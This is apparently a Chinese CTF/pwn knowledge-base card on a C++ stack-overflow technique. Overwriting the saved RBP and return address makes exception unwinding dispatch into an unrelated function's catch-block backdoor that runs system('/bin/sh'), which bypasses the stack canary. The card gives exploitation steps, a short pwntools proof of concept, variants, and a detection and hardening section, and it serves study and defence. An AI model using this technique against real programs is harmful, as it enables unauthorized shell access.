---
id: binary-pwn-stack-cpp-exception-borrowed-catch-handler-landing-pad
title: 伪造异常调用帧借用无关函数的 catch 后门：返回地址写进其 try 区、saved rbp 指向可写区，canary 校验被展开跳过
type: scenario
domain: binary
path: binary/pwn/stack
technique: cpp-exception-borrowed-catch-handler-landing-pad
tags:
- pwn
- stack
- cpp
- exception
- unwind
- landing-pad
- cxa-throw
- canary-bypass
- pie
- linux
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1124
  verified_at: '2026-12-13T06:20:02+08:00'
  notes: 已对照原文全文与8张图核对：图06 sub_2984 read(0,buf,0x30)大于8触发 throw runtime_error；图07 catch owned by 2515、landing pad 0x2531 内 __cxa_begin_catch 后 system(/bin/sh)；正文 exp 覆盖 saved rbp=base+0x5080、ret=base+0x251A；图08 本地 getshell。卡无比赛名与题目名，无版本信息不设。
url: /docs/binary/pwn/stack/binary-pwn-stack-cpp-exception-borrowed-catch-handler-landing-pad/
draft: false
kb_aliases:
- 借用 catch 后门
- 无关函数 catch landing pad
- catch 块 system 后门
- 异常展开跳过 canary 校验
- std::runtime_error 派发器
- exception unwind ret2catch
---

## 一句话结论

当 C++ 程序在栈溢出之后 `throw std::runtime_error`（例如 `read` 完再判断长度）时，覆盖 saved RBP 与返回地址即可操纵栈展开：把返回地址写成某个**带 `catch(std::runtime_error)` 且 catch 体内有 `system` 后门**的函数的 try 区内地址——即使该函数从未出现在调用链上——`_Unwind_RaiseException` 的 personality routine 也会把伪造帧认作该函数的帧并派发到其 catch landing pad 执行后门；saved RBP 只要指向任意可写地址（landing pad 会用 `[rbp-32]` 保存异常对象指针），漏洞函数的 canary 校验因正常尾声根本不执行而被完全跳过。

## 原理

- **溢出先于异常检查**：目标函数形如 `char buf[8]; canary = fs:0x28; if (read(0, buf, 0x30) > 8) { exception = __cxa_allocate_exception(...); __cxa_throw(exception, std::runtime_error, "Input too long"); } return canary - fs:0x28;`。`read` 的长度 0x30 先落地，超过 8 字节的判定在之后才发生，因此 0x30 字节的 payload 可以连续覆盖 canary、saved RBP 和返回地址，随后必然进入 `throw` 路径。
- **异常路径不执行正常尾声**：`throw` 调用 `_Unwind_RaiseException` 沿调用链展开，漏洞函数剩余的正常 epilogue（含 `__stack_chk_fail` 校验）从不会执行。canary 被改写不构成障碍——被改写的本就是注定被跳过的代码路径。
- **unwinder 用被覆盖的返回地址识别“调用者”**：Itanium ABI 的两阶段展开按 CFI 从栈上恢复每一帧：CFA 相对偏移处的 saved RBP 与返回地址。这两个值都来自溢出 payload。personality 用返回地址作为该帧 PC 去查 `.eh_frame` 与 `.gcc_except_table`：PC 若落在某个 try 区且该 try 有类型匹配的 catch，就返回“找到 handler”。
- **借无关函数的 catch**：程序里存在一个调试后门函数（反编译里可见 `catch(std::runtime_error) // owned by ...`），其 landing pad 逻辑为 `cmp rdx,1; jz catch_body; ... call __Unwind_Resume`，catch_body 内 `__cxa_begin_catch` 之后直接 `system("/bin/sh")`。把伪造帧的 PC（即返回地址）写进该函数的 try 区，personality 就会认为这一帧属于它并选中其 landing pad。函数是否真的在调用链上无关紧要——匹配依据只是栈上的返回地址。展开第二阶段以 `rax` = 异常对象指针、`rdx` = 1（catch 选择子）跳到 landing pad，于是走 catch 分支执行后门。
- **saved RBP 必须是可写地址**：landing pad 开头有 `mov [rbp-32], rax`（保存 catch 到的异常对象指针）等 rbp 相对写操作。saved RBP 被 payload 改成任意可写地址（如 PIE 基址 + BSS 偏移）即可让这些写入落在安全位置；若填不可写值会在进入 catch 体前崩溃。
- **PIE 需要基址**：返回地址必须精确指向目标函数 try 区内的地址，因此 PIE 程序要先泄露代码基址（本例借 show 功能用 printf 打印指针泄露）。
- **成立前提归纳**：① 溢出后触发异常；② 二进制里存在 catch 类型匹配且 catch 体有敏感 sink 的后门函数（真实程序中这类“捕获即执行”的调试残留并不罕见）；③ 能覆盖 saved RBP 与返回地址；④ 知道可写地址（PIE 需泄露基址）。

## 触发条件

- Linux ELF，C++ 编译且启用异常（存在 `__cxa_allocate_exception`/`__cxa_throw`/`__cxa_begin_catch`/`_Unwind_Resume`）。
- 存在可达的栈溢出，且溢出发生在长度检查/`throw` 之前（`read` 完再判断、拷贝完再校验等模式）。
- 程序中存在带匹配类型 catch（如 `std::runtime_error`）的函数，且 catch 体内有 `system`/`exec*` 等 sink（调试后门或错误实现）；该函数不需要在调用链上，也不需要有正常调用者。
- 攻击者能控制 saved RBP 为可写地址，并能取得一个落入目标函数 try 区的代码地址（非 PIE 直接取常量，PIE 需先泄露基址）。

## 利用步骤

1. 逆向溢出函数：确认 `read`/拷贝长度大于缓冲区、且长度检查在其后执行 `throw`；记录缓冲区到 canary、saved RBP、返回地址的偏移。
2. 在 IDA 中搜索 `__cxa_throw` 与 `__cxa_begin_catch`，枚举所有 landing pad，找出 catch 体调用 `system`/`execve` 的后门块，记录其所属函数的 try 区范围与 landing pad 地址（可用异常视图或 `.gcc_except_table` 确认）。
3. 泄露代码基址：如借程序的 show/回显功能把栈上的返回地址随字符串一起 printf 出来，减去已知偏移得到 PIE base。
4. 构造 payload：填充到 saved RBP + `p64(可写地址)` + `p64(base + try区内地址)`；发送恰好越过检查阈值的长度触发 `throw`（如 read 上限 0x30、阈值 8，就发 0x30 字节）。
5. unwind 沿伪造帧找到借用函数的 catch，landing pad 以 `rdx=1` 进入 catch 体，`__cxa_begin_catch` 后执行 `system("/bin/sh")` 拿 shell。
6. 注意必须让控制流走真实的异常展开路径（`rdx` 由 unwinder 置 1）；直接把 `ret` 指向 landing pad 会因 `rdx` 不可控而落到 `__Unwind_Resume` 分支崩溃。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
p = process('./pwn')

base = 0x555555554000  # 实际需先泄露：例如 show 打印栈上返回地址后减固定偏移

payload  = b'\x00' * 0x20         # 填满 buf[8] + canary + 局部区（异常路径不校验 canary）
payload += p64(base + 0x5080)     # saved RBP = 可写 BSS 地址（landing pad 会写 [rbp-32]）
payload += p64(base + 0x251a)     # 伪造帧 PC：带 catch(std::runtime_error) 后门函数的 try 区内地址
p.sendlineafter(b'favorite number', payload)   # read(0, buf, 0x30) 读满后判定 >8 -> __cxa_throw
p.interactive()                   # unwind 派发到 catch，system("/bin/sh")
```

## 变体与关联

- 与 [[binary-pwn-stack-cpp-exception-unwind-landing-pad-canary-bypass]] 的区别：那张卡把返回地址改写为**真实调用方** try 块的 landing pad / join 点，之后还要处理 landing pad 的 canary 校验并接 ROP；本卡借用的是**从未出现在调用链上**的函数的 catch 块，catch 体本身即 sink（system 后门），不需要 canary 泄露，但 saved RBP 必须指向可写区以满足 landing pad 的 rbp 相对写。
- 与 [[binary-pwn-stack-chop-cxa-call-unexpected-golden-gadget]] 同属“伪造 PC 命中不相关函数的 try 区触发异常派发”，但本卡目标不是 golden gadget 任意指针调用，而是直接借用业务代码里现成的 catch 后门。
- 与 [[ctf-pwn-cpp-exception-catch-hidden-shell]] 的关系：后者靠正常逻辑触发异常进入自己的 catch；本卡是用内存破坏把异常强行派发进一个原本不可达的 catch 后门。
- 边界：`-fno-exceptions` 编译、无匹配类型 catch、catch 体无 sink、或程序使用 `-fomit-frame-pointer` 导致无法通过 saved RBP 伪造帧时失效；CET shadow stack / CFI 可提高伪造帧与 landing pad 转移的门槛。

## 检测与防御

- **代码审计**：搜索 `__cxa_begin_catch` 之后调用 `system`/`exec*`/自定义 shell 的 catch 块，这类“捕获即执行”调试后门应删除；先拷贝后校验再 `throw` 的代码模式要改为先校验后拷贝（`read` 限长、`fgets`、`std::string`）。
- **加固**：启用 PIE/ASLR 并避免代码地址泄露；不需要异常时用 `-fno-exceptions` 缩小面；canary 对本手法无效（异常展开跳过正常尾声），真正的防护是 CFI/CET 与消除溢出。
- **检测特征**：崩溃/执行现场 RIP 落在异常 landing pad（`__cxa_begin_catch` 附近）而调用链上并不存在对应 try；`_Unwind_RaiseException` 展开时栈上 saved RBP 指向数据段；业务输入超长后进程未崩溃反而执行 `system`。
